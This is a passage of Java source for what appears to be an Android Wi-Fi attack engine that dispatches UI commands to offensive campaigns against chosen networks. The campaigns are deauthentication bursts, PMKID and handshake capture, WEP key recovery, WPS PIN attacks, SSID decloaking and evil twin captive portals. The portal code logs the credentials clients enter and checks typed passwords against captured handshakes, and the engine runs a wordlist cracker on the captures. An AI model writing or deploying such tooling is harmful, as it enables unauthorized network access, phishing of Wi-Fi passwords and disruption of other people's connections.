package opx.wifi.engine;

import android.content.Context;
import android.hardware.usb.UsbDevice;
import android.hardware.usb.UsbManager;
import android.util.Log;

import opx.wifi.AppLog;
import opx.wifi.UsbHostBridge;
import opx.wifi.engine.capture.HandshakeBook;
import opx.wifi.engine.chips.ChipCatalog;
import opx.wifi.engine.attacks.Campaign;
import opx.wifi.engine.attacks.DeauthCampaign;
import opx.wifi.engine.attacks.DecloakCampaign;
import opx.wifi.engine.attacks.EvilTwin;
import opx.wifi.engine.attacks.PmkidCampaign;
import opx.wifi.engine.attacks.WepCampaign;
import opx.wifi.engine.attacks.WpsSupplicantCampaign;
import opx.wifi.engine.capture.Handshake;
import opx.wifi.engine.capture.Verify;
import opx.wifi.engine.crack.CpuCracker;
import opx.wifi.engine.crack.WpsPinDb;
import opx.wifi.engine.crack.WpsPins;
import opx.wifi.engine.chips.WifiChip;
import opx.wifi.engine.chips.firmware.FirmwareStore;
import opx.wifi.engine.chips.ChipRegistry;
import opx.wifi.engine.chips.Driver;
import opx.wifi.engine.chips.RootChip;
import opx.wifi.engine.dot11.Eapol;
import opx.wifi.engine.dot11.Mac;
import opx.wifi.engine.dot11.Parser;

import opx.wifi.engine.dot11.Frame;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * The headless engine, in the app's own process: it speaks the same line protocol the screens
 * already use, one JSON object per command in and one event out.
 * <p>
 * This is the layer that replaces the external engine process. Its command and event names are
 * the protocol the app has always spoken, so the UI keeps its contract while the work behind it
 * is our own code, with no runtime to install and no interpreter to spawn.
 */
public final class NativeEngine {

    public static final String VERSION = "1.0.0";

    /** Every event the engine emits, in the same shape the app already parses. */
    public interface Listener {
        void onEvent(JSONObject event);
    }

    private static NativeEngine instance;

    private final Context context;
    private final Listener listener;
    private final ScanBook scan = new ScanBook();
    private final HandshakeBook handshakes = new HandshakeBook();
    private final ScanEngine scanEngine = new ScanEngine(scan);
    private final ProbeBook probes = new ProbeBook();
    private final WepBook wep = new WepBook();
    private final ExecutorService cracker = Executors.newSingleThreadExecutor(runnable -> {
        Thread thread = new Thread(runnable, "opx-crack");
        thread.setDaemon(true);
        return thread;
    });
    private volatile boolean cracking;
    private final java.util.Set<String> silenced =
            java.util.Collections.newSetFromMap(new java.util.concurrent.ConcurrentHashMap<>());
    private volatile WifiChip chip;
    /** Rooted WPS through wpa_supplicant (works without monitor mode or injection). */
    private volatile RootSupplicant wpsSupplicant;
    /** Every adapter wifi4's array pools, by USB path; the first one is also {@link #chip}. */
    private final java.util.Map<String, WifiChip> cards = new java.util.LinkedHashMap<>();
    private volatile Campaign campaign;
    private volatile String campaignKind;
    private volatile String campaignBssid;
    private volatile EvilTwin twin;
    private final ExecutorService worker = Executors.newSingleThreadExecutor(runnable -> {
        Thread thread = new Thread(runnable, "opx-native-engine");
        thread.setDaemon(true);
        return thread;
    });
    private volatile boolean stopped;

    private NativeEngine(Context context, Listener listener) {
        this.context = context;
        this.listener = listener;
    }

    /** Start the engine for {@code listener}; the {@code ready} event follows immediately. */
    public static synchronized NativeEngine start(Context context, Listener listener) {
        if (instance != null) return instance;
        NativeEngine engine = new NativeEngine(context.getApplicationContext(), listener);
        instance = engine;
        JSONObject ready = new JSONObject();
        try {
            ready.put("event", "ready");
            ready.put("version", VERSION);
            ready.put("runtime", engine.runtime());
        } catch (Exception ignored) {
            // A ready event without fields still tells the UI the engine is up.
        }
        engine.emit(ready);
        return engine;
    }

    public static synchronized void stop() {
        if (instance == null) return;
        instance.shutdown();
        instance = null;
    }

    public static synchronized boolean isRunning() {
        return instance != null && !instance.stopped;
    }

    /**
     * Prepare the capture directories in the background once the service is ready, so the
     * first Vault or Keys screen opens with content without waiting on file creation.
     */
    public static void warmup(Context context) {
        if (context == null) return;
        final Context app = context.getApplicationContext();
        Thread thread = new Thread(() -> {
            try {
                CaptureIndex.capturesDir(app);
                Vault.dir(app);
                AppLog.info("OpxEngine", "capture vault ready");
            } catch (Throwable failed) {
                // Warmup is only a speed-up; the first request still builds the index itself.
                AppLog.info("OpxEngine", "warmup skipped: " + failed.getMessage());
            }
        }, "opx-warmup");
        thread.setDaemon(true);
        thread.start();
    }

    /** Feed one command; a long campaign never blocks the caller or the next command. */
    public void send(JSONObject command) {
        if (stopped || command == null) return;
        worker.execute(() -> dispatch(command));
    }

    private void dispatch(JSONObject command) {
        String name = command.optString("cmd");
        try {
            switch (name) {
                case "":
                    error("no command");
                    break;
                case "ping":
                    emit(event("ready").put("version", VERSION).put("runtime", runtime()));
                    break;
                case "status":
                    emit(statusEvent());
                    break;
                case "usb_attach":
                    usbAttach();
                    break;
                case "usb_lost":
                    usbLost();
                    break;
                case "config":
                    emit(event("config").put("dfs", command.optBoolean("dfs", false)));
                    break;
                case "devices":
                    devices();
                    break;
                case "targets":
                    targets();
                    break;
                case "probed":
                    emit(event("probed").put("ssids", new JSONArray(probes.ssids())));
                    break;
                case "deauth_client":
                case "deauth_all":
                    if ("deauth_all".equals(name)) {
                        deauthAll(command.optString("bssid"));
                    } else {
                        deauthClient(command.optString("bssid"), command.optString("client"));
                    }
                    break;
                case "silence":
                    silenced(command.optString("bssid"), command.optBoolean("on", true));
                    break;
                case "chop": {
                    JSONObject config = event("config");
                    config.put("chop", command.optBoolean("on", false));
                    emit(config);
                    break;
                }
                case "verify_psk":
                    verifyPsk(command.optString("bssid"), command.optString("psk"));
                    break;
                case "scan":
                    scan(command.optInt("seconds", 0));
                    break;
                case "stop_scan":
                    stopScan();
                    break;
                // The old wifi4-prefixed commands stay as aliases on the Java engine, so an
                // older screen keeps working while nothing runs in the Python backend.
                case "wifi4_scan":
                    scan(command.optInt("seconds", 0));
                    break;
                case "wifi4_stop_scan":
                    stopScan();
                    emitQuietly(event("wifi4_scan_stopped").put("stopped", true));
                    break;
                case "wifi4_targets":
                    targets();
                    emitQuietly(event("wifi4_targets").put("count", scan.size()));
                    break;
                case "wifi4_attack":
                    attackCommand(command);
                    break;
                case "wifi4_stop_attack":
                    stopAttack();
                    emitQuietly(event("wifi4_attack_stopped").put("stopped", true));
                    break;
                case "wifi4_status":
                    wifi4Status();
                    break;
                case "captures":
                    captures();
                    break;
                case "import_captures":
                    importCaptures(command);
                    break;
                case "interfaces":
                    interfaces();
                    break;
                case "crack_tools":
                    crackTools();
                    break;
                case "cpu_crack":
                case "crack":
                    crack(command);
                    break;
                case "stop_crack":
                    stopCrack();
                    break;
                case "crack_status":
                    crackStatus();
                    break;
                case "attack": {
                    String kind = command.optString("kind");
                    if (("wps".equals(kind) || "pin".equals(kind) || "pbc".equals(kind))
                            && rootSupplicantActive()) {
                        // Rooted phone: WPS goes through wpa_supplicant, so a chip without
                        // monitor mode or packet injection still runs the attack.
                        startRootSupplicantWps(command.optString("bssid"),
                                command.optJSONObject("options"));
                    } else {
                        attack(command);
                    }
                    break;
                }
                case "stop_attack":
                    stopAttack();
                    break;
                case "attack_status":
                    attackStatus();
                    break;
                case "stop":
                    releaseRadio();
                    emit(event("stopped"));
                    shutdown();
                    break;
                default:
                    error("unknown command: " + name);
                    break;
            }
        } catch (Exception e) {
            error(name + " failed: " + e.getMessage());
        }
    }

    private void devices() throws Exception {
        JSONArray devices = new JSONArray();
        List<String> paths = UsbFd.list();
        UsbManager manager = (UsbManager) context.getSystemService(Context.USB_SERVICE);
        for (String path : paths) {
            JSONObject entry = new JSONObject();
            entry.put("path", path);
            UsbDevice device = manager == null ? null : device(manager, path);
            if (device != null) {
                entry.put("name", device.getDeviceName());
                entry.put("vendor_id", device.getVendorId());
                entry.put("product_id", device.getProductId());
                String model = ChipCatalog.model(device.getVendorId(), device.getProductId());
                entry.put("model", model == null ? "unsupported" : model);
                entry.put("supported", model != null);
                String firmware = ChipCatalog.firmware(
                        device.getVendorId(), device.getProductId());
                entry.put("firmware", firmware == null ? JSONObject.NULL : firmware);
                // The adapter row prints description (chipset), so an empty device path never
                // leaves the app showing a bare dash for a card it has already opened.
                entry.put("description", model == null ? path : model);
                entry.put("chipset", firmware == null ? JSONObject.NULL : firmware);
                entry.put("firmware_bundled", firmware != null
                        && !FirmwareStore.forChip(context, firmware).isEmpty());
            }
            devices.put(entry);
        }
        if (rootModeEnabled()) {
            boolean granted = RootMonitor.rootAvailable();
            JSONObject entry = new JSONObject();
            entry.put("path", RootMonitor.PATH);
            entry.put("name", "internal");
            entry.put("vendor_id", 0);
            entry.put("product_id", 0);
            entry.put("model", granted ? "Internal WiFi (root monitor)" : "Internal WiFi (root access needed)");
            entry.put("supported", granted);
            entry.put("firmware", JSONObject.NULL);
            entry.put("description", granted ? "Internal WiFi (root monitor)" : "Internal WiFi (grant root access)");
            entry.put("chipset", granted ? "rootmon" : JSONObject.NULL);
            entry.put("firmware_bundled", false);
            entry.put("root", true);
            devices.put(entry);
        }
        emit(event("devices").put("devices", devices).put("usb", usbState()));
    }

    /** True when the user turned on the rooted internal-WiFi radio in Settings. */
    private boolean rootModeEnabled() {
        return context.getSharedPreferences("opx_settings", Context.MODE_PRIVATE)
                .getBoolean("root_mode", false);
    }

    /** Tune the adapter across the plan and fold every beacon it hears into the book. */
    private void scan(int seconds) throws Exception {
        if (scanEngine.isRunning()) {
            error("a scan is already running");
            return;
        }
        String path = firstSupportedDevice();
        if (path == null) {
            error(rootModeEnabled()
                    ? "no adapter is attached, and root mode has no internal WiFi access"
                    : "no supported adapter is attached");
            return;
        }
        scan.clear();
        WifiChip adapter = openChip(path);
        AppLog.info("OpxEngine", "adapter up: " + adapter.name() + " " + adapter.mac());
        scanEngine.setPlan(scanPlan(adapter));
        scanEngine.start();
        emit(event("scan_started").put("adapter", adapter.name()));
        adapter.startReceive(this::onFrame);

        WifiChip hopping = adapter;
        Thread hop = new Thread(() -> {
            int[] channels = scanEngine.plan();
            java.util.Set<Integer> failed = new java.util.HashSet<>();
            while (scanEngine.isRunning()) {
                int next = scanEngine.nextChannel();
                if (failed.contains(next)) {
                    if (failed.size() >= channels.length) {
                        scanEngine.stop();
                        break;
                    }
                    continue;
                }
                try {
                    hopping.setChannel(next);
                } catch (Exception e) {
                    failed.add(next);
                    if (scanEngine.isRunning()) error("channel " + next + ": " + e.getMessage());
                    if (failed.size() >= channels.length) {
                        scanEngine.stop();
                        break;
                    }
                    continue;
                }
                try {
                    Thread.sleep(120);
                } catch (InterruptedException interrupted) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
            emitScanDone();
        }, "opx-scan-hop");
        hop.setDaemon(true);
        hop.start();

        if (seconds > 0) {
            worker.execute(() -> {
                try {
                    Thread.sleep(seconds * 1000L);
                } catch (InterruptedException interrupted) {
                    Thread.currentThread().interrupt();
                    return;
                }
                stopScan();
            });
        }
    }

    /**
     * The channels the card can really tune, in scan-priority order (busy 1/6/11 first). A
     * 2.4 GHz-only card gets its 2.4 GHz plan instead of a 5 GHz channel it would reject; DFS
     * channels are hopped only when that preference is on.
     */
    private int[] scanPlan(WifiChip adapter) {
        boolean includeDfs = context.getSharedPreferences("opx_settings", Context.MODE_PRIVATE)
                .getBoolean("dfs_channels", false);
        int[] supported = adapter.supportedChannels();
        if (supported == null || supported.length == 0) supported = Driver.CHANNELS_2G;
        java.util.Set<Integer> dfs = new java.util.HashSet<>();
        for (int c : Driver.CHANNELS_DFS) dfs.add(c);
        java.util.List<Integer> allowed = new java.util.ArrayList<>();
        java.util.Set<Integer> seen = new java.util.HashSet<>();
        for (int c : supported) {
            if (c <= 0 || !seen.add(c)) continue;
            if (!includeDfs && dfs.contains(c)) continue;
            allowed.add(c);
        }
        if (allowed.isEmpty()) {
            for (int c : supported) if (c > 0) allowed.add(c);
        }
        int[] priority = {1, 6, 11};
        int[] ordered = new int[allowed.size()];
        int count = 0;
        for (int c : priority) if (allowed.contains(c)) ordered[count++] = c;
        for (int c : allowed) {
            if (c <= 14 && c != 1 && c != 6 && c != 11) ordered[count++] = c;
        }
        for (int c : allowed) if (c > 14) ordered[count++] = c;
        return java.util.Arrays.copyOf(ordered, count);
    }

    /** Every frame the radio hears: folded into the scan book and read for a handshake. */
    private void onFrame(byte[] mpdu, int rssi) {
        if (mpdu == null || mpdu.length < 24) return;
        scanEngine.feed(mpdu, rssi);
        capture(mpdu);
    }

    /**
     * Reads a data frame for a four-way handshake or a probe request for a name. A completed
     * pair is written to the vault once and reported as {@code capture_saved}.
     */
    private void capture(byte[] mpdu) {
        EvilTwin active = twin;
        if (active != null) active.onFrame(mpdu);
        int fc0 = mpdu[0] & 0xFF;
        int type = (fc0 >> 2) & 0x03;
        if (type == 2 && (mpdu[1] & 0x40) != 0) wep.feed(mpdu);
        if (type == 0 && Frame.subtype(fc0) == Frame.SUBTYPE_PROBE_REQ) {
            String ssid = Parser.probeRequestSsid(mpdu);
            byte[] requester = Parser.slice(mpdu, 10, 6);
            if (ssid != null) probes.record(Mac.text(requester), ssid);
            EvilTwin running = twin;
            if (running != null && ssid != null) running.offerProbe(requester);
            return;
        }
        if (type != 2) return;

        int headerLength = Mac.headerLength(fc0, mpdu[1] & 0xFF);
        Eapol eapol = Eapol.parse(mpdu, headerLength);
        if (eapol == null) return;

        boolean toDs = (mpdu[1] & 0x01) != 0;
        boolean fromDs = (mpdu[1] & 0x02) != 0;
        String addr1 = Mac.text(Parser.slice(mpdu, 4, 6));
        String addr2 = Mac.text(Parser.slice(mpdu, 10, 6));
        String addr3 = Mac.text(Parser.slice(mpdu, 16, 6));
        String bssid = toDs ? addr1 : (fromDs ? addr2 : addr3);
        String station = toDs ? addr2 : addr1;
        probes.associate(station, bssid);

        AccessPoint ap = scan.get(bssid);
        String ssid = ap == null ? "" : ap.ssid;
        Handshake known = handshakes.get(bssid, station);
        if (known != null && ap != null) {
            known.sha256 = ap.akms.contains("PSK-SHA256");
            known.ftPsk = ap.akms.contains("FT-PSK");
        }
        java.util.List<String> lines = handshakes.feed(bssid, station, ssid, eapol);
        Handshake stored = handshakes.get(bssid, station);
        if (stored != null && ap != null) {
            stored.sha256 = ap.akms.contains("PSK-SHA256");
            stored.ftPsk = ap.akms.contains("FT-PSK");
        }
        if (lines.isEmpty()) return;
        for (String line : lines) {
        try {
            java.io.File saved = Vault.save(context, "capture_" + bssid.replace(':', '-') + ".22000",
                    (line + "\n").getBytes(java.nio.charset.StandardCharsets.UTF_8));
            emit(event("capture_saved").put("file", saved.getName())
                    .put("bssid", bssid).put("count", Vault.list(context).size()));
        } catch (Exception e) {
            error("cannot save the capture: " + e.getMessage());
        }
        }
    }

    private WifiChip openChip(String path) throws Exception {
        WifiChip adapter = chip;
        if (adapter != null) {
            if (adapter.isUp()) return adapter;
            // The cached card died (unplug, firmware crash): wifi4's array died with it, so
            // both sides are dropped before this path opens a fresh one.
            releaseRadio();
        }
        if (RootMonitor.PATH.equals(path)) {
            RootChip root = new RootChip(context);
            root.connect(null);
            chip = root;
            cards.put(path, root);
            emitQuietly(statusEvent());
            return root;
        }
        UsbManager manager = (UsbManager) context.getSystemService(Context.USB_SERVICE);
        UsbDevice device = manager == null ? null : device(manager, path);
        if (device == null) throw new java.io.IOException("no USB device at " + path);
        Driver opened = ChipRegistry.open(context, device.getVendorId(),
                device.getProductId(), path);
        // ChipRegistry's open() already ran the staged bring-up, so this only caches it.
        adapter = opened;
        chip = adapter;
        cards.put(path, adapter);
        // The card is up now: tell the screens which interface is carrying the radio, so the
        // Wi-Fi card stops showing a dash in its INTERFACE cell while a scan runs.
        emitQuietly(statusEvent());
        return adapter;
    }

    /**
     * Search a wordlist against one saved capture (or every in-memory handshake for a BSSID).
     * Progress and the result are events; {@code stop_crack} ends the search early.
     */
    private void crack(JSONObject command) throws Exception {
        if (cracking) {
            error("a search is already running");
            return;
        }
        String captureId = command.optString("capture");
        String bssid = command.optString("bssid");
        String tool = command.optString("tool", "cpu_crack");
        if (!tool.isEmpty() && !"cpu_crack".equals(tool)) {
            error(tool + " is not available yet");
            return;
        }
        java.util.List<Handshake> targets = new java.util.ArrayList<>();
        if (!captureId.isEmpty()) {
            for (String line : CaptureIndex.lines(context, captureId)) {
                Handshake parsed = handshakeFromLine(line);
                if (parsed != null) targets.add(parsed);
            }
        } else {
            for (Handshake handshake : handshakes.list()) {
                if (!bssid.isEmpty() && !bssid.equalsIgnoreCase(handshake.bssid)) continue;
                if (handshake.eapolLine() != null || handshake.pmkidLine() != null) {
                    targets.add(handshake);
                }
            }
        }
        if (targets.isEmpty()) {
            error("no crackable capture for that network");
            return;
        }

        // Candidate source: the wordlists the sheet passes, else the legacy file/mask fields.
        java.util.List<java.io.File> wordlists = new java.util.ArrayList<>();
        JSONArray given = command.optJSONArray("wordlists");
        if (given != null) {
            for (int i = 0; i < given.length(); i++) {
                String path = given.optString(i);
                if (path.isEmpty()) continue;
                java.io.File list = new java.io.File(path);
                if (list.isFile()) wordlists.add(list);
            }
        }
        String file = command.optString("file");
        String mask = command.optString("mask");
        java.util.Iterator<String> candidates;
        long total;
        if (!wordlists.isEmpty()) {
            candidates = chain(wordlists);
            total = -1;
        } else if (!file.isEmpty()) {
            java.io.File list = new java.io.File(file);
            if (!list.isFile()) {
                error("no such wordlist: " + file);
                return;
            }
            candidates = CpuCracker.wordlist(list, command.optString("rules"));
            total = -1;
        } else if (!mask.isEmpty()) {
            candidates = CpuCracker.expand(mask);
            total = CpuCracker.count(mask);
        } else {
            error("no wordlist selected");
            return;
        }

        cracking = true;
        JSONObject started = event("crack_started");
        started.put("capture", captureId).put("tool", tool.isEmpty() ? "cpu_crack" : tool)
                .put("targets", targets.size()).put("total", total);
        emit(started);

        java.util.Iterator<String> source = candidates;
        long expected = total;
        cracker.execute(() -> {
            try {
                CpuCracker.Match match = CpuCracker.crack(targets, source, expected,
                        (tried, all, candidate) -> {
                            JSONObject progress = event("crack_progress");
                            try {
                                progress.put("capture", captureId)
                                        .put("tried", tried).put("total", all)
                                        .put("percent", all > 0
                                                ? Math.round(tried * 1000.0 / all) / 10.0 : -1)
                                        .put("message", all > 0
                                                ? tried + " / " + all : tried + " tried")
                                        .put("detail", candidate == null ? "" : candidate)
                                        .put("last", candidate == null ? "" : candidate);
                            } catch (Exception ignored) {
                                // Plain types only.
                            }
                            emitQuietly(progress);
                        },
                        () -> !cracking);
                JSONObject done = event("crack_done");
                JSONArray found = new JSONArray();
                if (match != null) {
                    found.put(match.psk);
                    saveWpaKey(match.handshake.bssid, match.psk);
                }
                done.put("capture", captureId);
                done.put("ok", match != null);
                done.put("keys", found);
                done.put("psk", match == null ? JSONObject.NULL : match.psk);
                done.put("tried", match == null ? 0 : match.tried);
                done.put("seconds", match == null ? 0 : match.millis / 1000);
                done.put("message", match == null ? "" : "Cracked! Key: " + match.psk);
                emitQuietly(done);
                if (match != null) {
                    emitQuietly(event("capture_saved").put("bssid", match.handshake.bssid));
                }
            } catch (Exception e) {
                error("the search failed: " + e.getMessage());
            } finally {
                cracking = false;
            }
        });
    }

    /** Keep what a client typed into the portal, next to the other captures. */
    private void savePortal(String bssid, JSONObject fields) {
        if (fields == null) return;
        StringBuilder text = new StringBuilder();
        for (java.util.Iterator<String> it = fields.keys(); it.hasNext(); ) {
            String key = it.next();
            text.append(key).append('=').append(fields.optString(key)).append('\n');
        }
        if (text.length() == 0) return;
        try {
            Vault.save(context, "portal_" + (bssid == null ? "unknown" : bssid.replace(':', '-')) + ".txt",
                    text.toString().getBytes(java.nio.charset.StandardCharsets.UTF_8));
        } catch (Exception e) {
            error("cannot save the portal capture: " + e.getMessage());
        }
    }

    /** Keep a recovered WEP key next to the other captures. */
    private void saveWepKey(String bssid, String key) {
        if (key == null || key.isEmpty()) return;
        try {
            Vault.save(context, "wep_" + (bssid == null ? "unknown" : bssid.replace(':', '-')) + ".key",
                    (key + "\n").getBytes(java.nio.charset.StandardCharsets.UTF_8));
        } catch (Exception e) {
            error("cannot save the WEP key: " + e.getMessage());
        }
    }

    /** Write one hashline to the vault and announce it, whoever captured it. */
    private void saveCaptureLine(String bssid, String line) {
        if (line == null || line.isEmpty()) return;
        try {
            java.io.File saved = Vault.save(context,
                    "capture_" + (bssid == null ? "unknown" : bssid.replace(':', '-')) + ".22000",
                    (line + "\n").getBytes(java.nio.charset.StandardCharsets.UTF_8));
            emit(event("capture_saved").put("file", saved.getName())
                    .put("bssid", bssid).put("count", Vault.list(context).size()));
        } catch (Exception e) {
            error("cannot save the capture: " + e.getMessage());
        }
    }

    /** One targeted deauth burst at a single station. */
    private void deauthClient(String bssid, String client) throws Exception {
        WifiChip adapter = requireChip(bssid);
        if (adapter == null) return;
        adapter.transmit(Frame.deauth(Mac.of(bssid), Mac.of(client), 7));
        JSONObject done = event("attack_done");
        done.put("ok", true).put("kind", "deauth_client");
        emit(done);
    }

    private void deauthAll(String bssid) throws Exception {
        WifiChip adapter = requireChip(bssid);
        if (adapter == null) return;
        adapter.transmit(Frame.deauthAll(Mac.of(bssid), 7));
        JSONObject done = event("attack_done");
        done.put("ok", true).put("kind", "deauth_all");
        emit(done);
    }

    private WifiChip requireChip(String bssid) throws Exception {
        String path = firstSupportedDevice();
        if (path == null) {
            error("no supported adapter is attached");
            return null;
        }
        WifiChip adapter = openChip(path);
        AccessPoint target = scan.get(bssid);
        if (target != null && target.channel > 0) adapter.setChannel(target.channel);
        return adapter;
    }

    private void silenced(String bssid, boolean on) {
        if (on) {
            silenced.add(bssid);
        } else {
            silenced.remove(bssid);
        }
        JSONObject reply = event("silence");
        try {
            reply.put("bssid", bssid).put("on", on);
        } catch (Exception ignored) {
            // A string and a boolean cannot fail to serialize.
        }
        emitQuietly(reply);
    }

    /** Check a candidate passphrase against the captured handshakes for this network. */
    private void verifyPsk(String bssid, String psk) {
        boolean ok = false;
        boolean any = false;
        String matched = null;
        String wanted = bssid == null ? "" : bssid.toLowerCase(java.util.Locale.US);
        java.util.List<Handshake> targets = new java.util.ArrayList<>(handshakes.list());
        targets.addAll(savedHandshakes(bssid));
        for (Handshake handshake : targets) {
            if (!wanted.isEmpty() && !wanted.equalsIgnoreCase(handshake.bssid)) continue;
            any = true;
            if (Verify.psk(handshake, psk)) {
                ok = true;
                matched = handshake.bssid;
                break;
            }
        }
        if (ok) saveWpaKey(matched, psk);
        JSONObject reply = event("psk_verified");
        try {
            reply.put("ok", ok).put("have_handshake", any);
        } catch (Exception ignored) {
            // Two booleans cannot fail to serialize.
        }
        emitQuietly(reply);
    }

    /** The vault check a password typed on the portal is run against. */
    private opx.wifi.engine.portal.UserspaceAp.Verifier portalVerifier(String bssid) {
        return password -> {
            String wanted = bssid == null ? "" : bssid.toLowerCase(java.util.Locale.US);
            java.util.List<Handshake> targets = new java.util.ArrayList<>(handshakes.list());
            targets.addAll(savedHandshakes(bssid));
            for (Handshake handshake : targets) {
                if (!wanted.isEmpty() && !wanted.equalsIgnoreCase(handshake.bssid)) continue;
                if (Verify.psk(handshake, password)) {
                    saveWpaKey(handshake.bssid, password);
                    return true;
                }
            }
            return false;
        };
    }

    /** Start one campaign against one BSSID on the open adapter. */
    private void attack(JSONObject command) throws Exception {
        if (campaign != null) {
            error("an attack is already running");
            return;
        }
        String kind = command.optString("kind");
        String bssid = command.optString("bssid");
        if (bssid.isEmpty()) {
            error("no target BSSID");
            return;
        }
        String path = firstSupportedDevice();
        if (path == null) {
            error("no supported adapter is attached");
            return;
        }
        WifiChip adapter = openChip(path);
        AccessPoint target = scan.get(bssid);
        if (target != null && target.channel > 0) adapter.setChannel(target.channel);

        JSONObject options = command.optJSONObject("options");
        if (options != null && ("eviltwin".equals(kind) || "captive".equals(kind)
                || "portal".equals(kind))) {
            // The sheet's Evil Twin keys: twin_channel and twin_bssid are the old modal names.
            try {
                JSONObject copy = new JSONObject(options.toString());
                if (!copy.has("channel") && copy.has("twin_channel")) {
                    copy.put("channel", copy.optInt("twin_channel"));
                }
                if (!copy.has("rounds") && copy.has("punt_once")) {
                    copy.put("rounds", copy.optBoolean("punt_once") ? 20 : 600);
                }
                options = copy;
                if ("eviltwin".equals(kind) && options.optBoolean("portal")) kind = "portal";
            } catch (Exception ignored) {
                // Unreadable options keep their defaults.
            }
        }
        Campaign starting;
        switch (kind) {
            case "deauth":
                starting = new DeauthCampaign(adapter, bssid, options);
                break;
            case "decloak":
                starting = new DecloakCampaign(adapter, bssid, options, probes, scan);
                break;
            case "pmkid":
                starting = new PmkidCampaign(adapter, bssid, options, scan, handshakes);
                break;
            case "wep":
                starting = new WepCampaign(adapter, bssid, options, wep);
                break;
            case "eviltwin": {
                EvilTwin eviltwin = new EvilTwin(adapter, bssid, options, scan, false);
                eviltwin.setVerifier(portalVerifier(bssid));
                starting = eviltwin;
                break;
            }
            case "captive":
            case "portal": {
                EvilTwin captive = new EvilTwin(adapter, bssid, options, scan, true);
                captive.setVerifier(portalVerifier(bssid));
                starting = captive;
                break;
            }
            default:
                error(kind + " is not available yet");
                return;
        }

        launchCampaign(kind, bssid, starting);
    }

    /** Run one campaign on the engine worker and report its events and result. */
    private void launchCampaign(String kind, String bssid, Campaign starting) {
        campaign = starting;
        campaignKind = kind;
        campaignBssid = bssid;
        if (starting instanceof EvilTwin) twin = (EvilTwin) starting;
        JSONObject begun = event("attack_started");
        try {
            begun.put("kind", kind).put("bssid", bssid);
        } catch (Exception ignored) {
            // Two plain strings.
        }
        emit(begun);
        Campaign running = starting;
        worker.execute(() -> {
            boolean ok = true;
            String summary = "";
            try {
                running.start(entry -> {
                    String name = entry.optString("event");
                    if ("capture_line".equals(name)) {
                        saveCaptureLine(entry.optString("bssid"), entry.optString("line"));
                        return;
                    }
                    if ("wep_key".equals(name)) {
                        saveWepKey(entry.optString("bssid"), entry.optString("key"));
                    }
                    if ("portal_credentials".equals(name)) {
                        savePortal(entry.optString("bssid"), entry.optJSONObject("fields"));
                    }
                    emitQuietly(entry);
                });
                summary = running.summary();
                if (running instanceof WpsSupplicantCampaign) {
                    ok = ((WpsSupplicantCampaign) running).found();
                }
            } catch (Exception e) {
                ok = false;
                summary = e.getMessage();
            } finally {
                campaign = null;
                twin = null;
                JSONObject done = event("attack_done");
                try {
                    done.put("ok", ok).put("kind", kind)
                            .put("summary", summary == null ? "" : summary);
                    if (running instanceof WpsSupplicantCampaign) {
                        done.put("keys", ((WpsSupplicantCampaign) running).resultKeys());
                    }
                } catch (Exception ignored) {
                    // Plain values only.
                }
                emitQuietly(done);
            }
        });
    }

    private void stopAttack() {
        Campaign running = campaign;
        campaign = null;
        if (running != null) running.stop();
        emitQuietly(event("attack_stopped"));
    }

    private void attackStatus() {
        JSONObject status = event("attack_status");
        try {
            boolean running = campaign != null;
            String kind = campaignKind;
            String bssid = campaignBssid;
            status.put("running", running);
            status.put("kind", kind == null ? JSONObject.NULL : kind);
            status.put("bssid", bssid == null ? JSONObject.NULL : bssid);
            // The monitor dialog is built from these: enrich from the scan book so a
            // reopened screen shows the right network and channel, not blanks.
            AccessPoint ap = bssid == null ? null : scan.get(bssid.toLowerCase(java.util.Locale.US));
            status.put("ssid", ap == null ? "" : ap.ssid);
            status.put("channel", ap == null ? 0 : ap.channel);
        } catch (Exception ignored) {
            // Every value is a plain type.
        }
        emitQuietly(status);
    }

    // -- adapter pool, targets, captures and cracking ------------------------------------

    /**
     * Bring up every attached adapter the chip registry claims, one at a time, so a hub's cards
     * can be pooled. A card that refuses to open is skipped: the pool keeps whatever came up.
     */
    private void openAllChips() {
        UsbManager manager = (UsbManager) context.getSystemService(Context.USB_SERVICE);
        java.util.List<String> paths;
        try {
            paths = UsbFd.list();
        } catch (Exception failed) {
            AppLog.info("OpxEngine", "cannot ask the bridge for devices: " + failed.getMessage());
            return;
        }
        for (String path : paths) {
            if (cards.containsKey(path)) continue;
            try {
                UsbDevice device = manager == null ? null : device(manager, path);
                if (device == null) continue;
                if (!ChipRegistry.hasDriver(context, device.getVendorId(),
                        device.getProductId())) {
                    continue;
                }
                WifiChip opened = ChipRegistry.open(context, device.getVendorId(),
                        device.getProductId(), path);
                cards.put(path, opened);
                if (chip == null) chip = opened;
            } catch (Exception failed) {
                AppLog.info("OpxEngine", "adapter " + path + " stayed closed: "
                        + failed.getMessage());
            }
        }
        emitQuietly(statusEvent());
    }

    /** The cards the AP sheet's selects offer, with the fields it reads off each member. */
    private JSONArray interfaceInfo() {
        JSONArray rows = new JSONArray();
        int index = 0;
        for (WifiChip card : cards.values()) {
            JSONObject row = new JSONObject();
            String name = "wlan" + index++;
            try {
                Driver.FakeMacSupport fake = card instanceof Driver
                        ? ((Driver) card).fakeMacSupport() : Driver.FakeMacSupport.UNIMPLEMENTED;
                boolean spoofable = fake == Driver.FakeMacSupport.SPOOFABLE;
                boolean host = spoofable || fake == Driver.FakeMacSupport.FIXED_MAC;
                String mac = card.mac() == null ? "" : card.mac().toLowerCase(java.util.Locale.US);
                JSONArray channels = new JSONArray();
                for (int channel : card.supportedChannels()) channels.put(channel);
                row.put("name", name)
                        .put("label", card.name() == null ? name : card.name())
                        .put("host", host).put("spoofable", spoofable)
                        .put("mac", mac).put("channels", channels);
            } catch (Exception ignored) {
                // A partially described card is still usable by name.
            }
            rows.put(row);
        }
        return rows;
    }

    private static JSONArray interfaceNames(JSONArray pooled) {
        JSONArray names = new JSONArray();
        for (int i = 0; i < pooled.length(); i++) {
            JSONObject info = pooled.optJSONObject(i);
            String name = info == null ? pooled.optString(i, "") : info.optString("name", "");
            if (!name.isEmpty()) names.put(name);
        }
        return names;
    }

    /** The cards the sheet's selects offer: the wifi4_interfaces reply. */
    private void interfaces() {
        JSONArray pooled = interfaceInfo();
        JSONObject reply = event("wifi4_interfaces");
        try {
            reply.put("interfaces", interfaceNames(pooled)).put("interface_info", pooled);
        } catch (Exception ignored) {
            // Plain values only.
        }
        emitQuietly(reply);
    }

